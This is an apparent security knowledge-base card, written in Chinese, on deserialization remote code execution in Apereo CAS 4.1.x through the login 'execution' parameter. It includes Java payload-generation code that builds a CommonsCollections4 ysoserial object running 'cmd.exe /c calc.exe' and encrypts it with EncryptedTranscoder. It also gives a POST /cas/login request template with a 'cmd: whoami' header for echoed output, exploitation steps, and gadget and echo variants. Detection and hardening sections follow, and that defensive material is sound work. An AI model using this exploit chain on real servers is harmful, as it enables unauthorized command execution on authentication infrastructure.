---
id: web-java-component-apereo-cas41-execution-encryptedtranscoder-deserialization-echo
title: Apereo CAS 4.1.x execution 参数反序列化 RCE：EncryptedTranscoder AES+GZIP 解包后 readObject，CommonsCollections4 执行命令并支持回显
type: scenario
domain: web
path: web/java/component
technique: apereo-cas-4.1-execution-encryptedtranscoder-aes-gzip-readobject-commonscollections4-rce-echo
tags:
- java
- deserialization
- apereo-cas
- encryptedtranscoder
- aes
- gzip
- commonscollections4
- rce
- echo
- detection
cve: []
severity: critical
confidence: high
affected_versions: Apereo CAS 4.1.x
status: verified
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V985
  verified_at: '2026-11-21T01:18:26+08:00'
  notes: 已对照原文核对：App.java 以 CommonsCollections4 + cmd.exe /c calc.exe 生成 payload（截图03/08）、et.encode 后 Base64 与 URLEncoder 组成 uuid_密文（截图04 填入 execution 弹计算器）；decode 流程为 cipherBean.decrypt→GZIPInputStream（compression 时）→ObjectInputStream.readObject（截图09），与卡片一致；回显利用在请求头加 cmd:whoami 后响应回显 whoami 结果（截图06）；安全检测版 saveDecode 不 readObject 而是解出字节写文件并匹配 ysoserial 特征，输出 Detect ysoserial（截图10/11）。AES 为 CAS EncryptedTranscoder 实现细节（原文截图显示 cipherBean.encrypt，未展开算法），卡片按已知实现标注。原文未给 CVE，cve 留空；affected_versions 按标题归一为 Apereo CAS 4.1.x。dedup 与 CAS 5.3.16 heapdump 伪造 execution 链及通用 readObject 卡版本/入口/链不同，判 new。worker 未读图，本 verifier 补读 03/04/06/07/08/09/10/11 关键图。未在真实目标复测。
url: /docs/web/java/component/web-java-component-apereo-cas41-execution-encryptedtranscoder-deserialization-echo/
draft: false
kb_aliases:
- Apereo CAS 4.1 反序列化
- CAS execution 反序列化
- EncryptedTranscoder 反序列化
- Apereo-CAS-Attack
- CAS 回显利用
- ysoserial CAS 改造
---

## 一句话结论

Apereo CAS 4.1.x 处理登录流程的 `execution` 参数时，`EncryptedTranscoder.decode()` 会依次做 Base64 解码、AES 解密、GZIP 解压，然后把得到的字节直接交给 `ObjectInputStream.readObject()`；攻击者用该版本已知/默认的加解密密钥，把 ysoserial 的 CommonsCollections4 对象按同样格式加密成 `<uuid>_<base64>` 并作为 `execution` 提交，即可在 CAS 服务端执行任意命令。原文还给出两条实用延伸：改造 ysoserial 在请求头带 `cmd:<命令>` 并把输出回显到响应（适用于目标不出网），以及不改 `readObject` 的安全解码/检测方法（解出字节后检查 `ysoserial` 特征判断告警真伪）。

## 原理

- **execution 参数的处理链**：CAS Web Flow 把对话状态序列化后用 `EncryptedTranscoder` 加密：`encode` 做序列化→GZIP 压缩→AES 加密→Base64；请求回来时 `decode` 反向执行 Base64 解码→AES 解密→GZIP 解压，最后 `ObjectInputStream.readObject()` 反序列化。由于加解密密钥在该版本中可知（工具内置），攻击者能对任意序列化对象生成合法密文，`readObject` 便成了任意反序列化入口。
- **利用串格式**：`<UUID>_<Base64(密文)>`，例如 `String id = UUID.randomUUID().toString(); String data = URLEncoder.encode(id + "_" + payload, "UTF-8");`；提交到登录请求的 `execution` 字段即可（原文在 CAS 登录页抓包后 Repeater 改包）。
- **Gadget**：CAS 4.1.x 依赖树中包含 commons-collections 等库，使用 ysoserial 的 `CommonsCollections4`（或同类链）即可把 `command` 变成 `Runtime.exec`；原文以 `cmd.exe /c calc.exe` 验证。
- **回显为什么可行**：目标常常不出网（无法反连），纯执行看不到结果。改造后的 ysoserial 在请求头携带 `cmd:<命令>`，payload 中的 gadget 读取该头、执行命令并把 stdout 写回响应（或通过 CAS 的响应对象输出），从而直接在 Burp 响应中看到命令结果；原文的 payload 替换 `execution` 后，`cmd:xxx` 放头部即可。
- **检测思路（不触发 readObject）**：复制 `EncryptedTranscoder.decode` 的逻辑（Base64→AES→GZIP），但把解压后的字节直接写文件/做特征扫描，而不是 `readObject`。常见攻击者直接使用 ysoserial，字节流中会出现 `ysoserial` 特征串，命中即 `Detect ysoserial`；这也避免了检测工具自身被反制（原文明确警告不要走到 readObject）。
- **根因**：服务端对一个客户端可控、可伪造加密的 Web Flow 状态字段执行 Java 原生反序列化，且未使用类白名单/序列化过滤器；加密密钥的保密性一旦失效（默认/内置/泄露），完整性保护就等同于不存在。

## 触发条件

- 目标为存在该反序列化行为的 Apereo CAS 4.1.x，登录流程可访问（`/cas/login` 等）并接受 `execution` 参数。
- 攻击者掌握该版本对应的 EncryptedTranscoder 加密密钥（公开利用工具 `Apereo-CAS-Attack` 内置；同版本默认/构建密钥一致）。
- 目标 classpath 存在可用 gadget（如 commons-collections4）；JDK 版本允许对应链执行。
- 目标未部署 Java 反序列化过滤器（JEP 290）/未升级修复版本；回显利用还要求能读取请求头/响应对象。

## 利用步骤

1. 访问 CAS 登录页，抓取提交用户名密码的请求，定位 `execution` 参数（长 Base64 串）。
2. 使用公开工具生成 payload（原文源码方式）：

   ```java
   String type = "CommonsCollections4";
   String command = "cmd.exe /c calc.exe";
   String id = UUID.randomUUID().toString();
   EncryptedTranscoder et = new EncryptedTranscoder();
   Object obj = ObjectPayload.Utils.makePayloadObject(type, command);
   byte[] code = et.encode(obj);
   String payload = Base64.getEncoder().encodeToString(code);
   String data = URLEncoder.encode(id + "_" + payload, "UTF-8");
   ```

3. 把生成的 `<uuid>_<base64>` 填入 `execution`，发包；命令执行（原文弹出计算器）。
4. 不出网场景：改用改造后的 ysoserial 生成回显 payload（命令行示例 `java -jar ysoserial-managguogan-0.0.1-SNAPSHOT-all.jar encode CommonCollections4`），在请求头加 `cmd:<命令>`，提交后在响应中读取命令输出。
5. 告警研判/检测：用安全解码工具对 `execution` 做 Base64→AES→GZIP 解码但不 `readObject`，检查字节流是否含 `ysoserial` 等特征（`java -jar ... decode <base64> 1.txt`），命中即判为攻击流量。
6. 授权测试后清理；生产排查升级 CAS、轮换密钥。

## PoC

生成利用串的核心（原文）：

```java
String type = "CommonsCollections4";
String command = "cmd.exe /c calc.exe";
String id = UUID.randomUUID().toString();
EncryptedTranscoder et = new EncryptedTranscoder();
Object obj = ObjectPayload.Utils.makePayloadObject(type, command);
byte[] code = et.encode(obj);
String payload = Base64.getEncoder().encodeToString(code);
String data = URLEncoder.encode(id + "_" + payload, "UTF-8");
```

提交格式（登录请求中的 `execution` 字段）：

```http
POST /cas/login HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
cmd: whoami

username=test&password=test&execution=<uuid>_<base64(AES(GZIP(serialized CC4 payload)))>&_eventId=submit&geolocation=
```

回显 payload 在请求头 `cmd:` 中放命令，响应体返回命令输出。安全检测：

```bash
java -jar ysoserial-mangguogan-0.0.1-SNAPSHOT-all.jar decode <execution_base64> 1.txt
# 解出字节中出现 ysoserial 特征即 Detect ysoserial
```

说明：原文在本地 CAS 4.1.x 环境复现命令执行与回显；未在真实目标执行。

## 变体与关联

- **版本/密钥变体**：不同 CAS 4.1.x 构建的 EncryptedTranscoder 密钥可能不同；工具内置密钥不匹配时需从泄露的配置/堆转储/源码获取。CAS 5.x 的 `execution` 走 Webflow 加密（`WebflowConversationStateCipherExecutor`），与 4.1.x 的原生反序列化不同，见 `[[web-java-component-apereo-cas-heapdump-flow-execution-key-forgery]]`（堆转储取密钥伪造 execution 的另一条链）。
- **gadget 变体**：CommonsCollections4 之外可用 CC1/CC5/CC6、Spring 等目标 classpath 可用的 ysoserial 链；JDK 高版本受模块限制时改用无模块依赖链。
- **回显变体**：除请求头携带命令外，还可把输出写入响应头/Cookie、通过异常栈回显、或写入 Web 目录文件后访问；核心是 gadget 内获取当前请求/响应对象。
- **检测/防御关联**：Java 反序列化过滤器、WAF 对 `execution` 的 Base64 特征检测；同类“加密状态字段被反序列化”问题可参考 `[[web-java-deser-jackson-logback-jndiconnectionsource-lookup]]` 等 JNDI gadget 卡，本卡是 CAS 特有的 Web Flow 加密状态反序列化。

## 检测与防御

- **修复**：升级到修复该问题的 Apereo CAS 版本；对 Web Flow 状态使用安全序列化/白名单；轮换 `cas.webflow.crypto` 相关密钥，避免使用公开/默认密钥。
- **防护**：部署 Java 反序列化过滤器（JEP 290 `jdk.serialFilter`，只允许必要类）；对 `execution` 字段做长度/格式/熵校验，拒绝异常长或非预期 Base64。
- **检测**：登录接口 `execution` 参数出现 `<uuid>_<超长 Base64>` 结构；解码后字节流含 `ysoserial`、`CommonsCollections`、`InvokerTransformer`、`TemplatesImpl` 等特征；CAS 进程启动 `cmd.exe`/`/bin/sh` 等子进程；响应异常包含命令输出。
- **研判方法**：按原文安全解码器解码到文件再匹配特征，**不要**直接 `readObject`；对命中样本保留原始请求与解码字节作为告警举证。
- **加固**：CAS 最小权限运行、出站限制（回显不影响命令执行，出网限制不能防 RCE 只能降低外连风险）；及时更新依赖与 JDK。
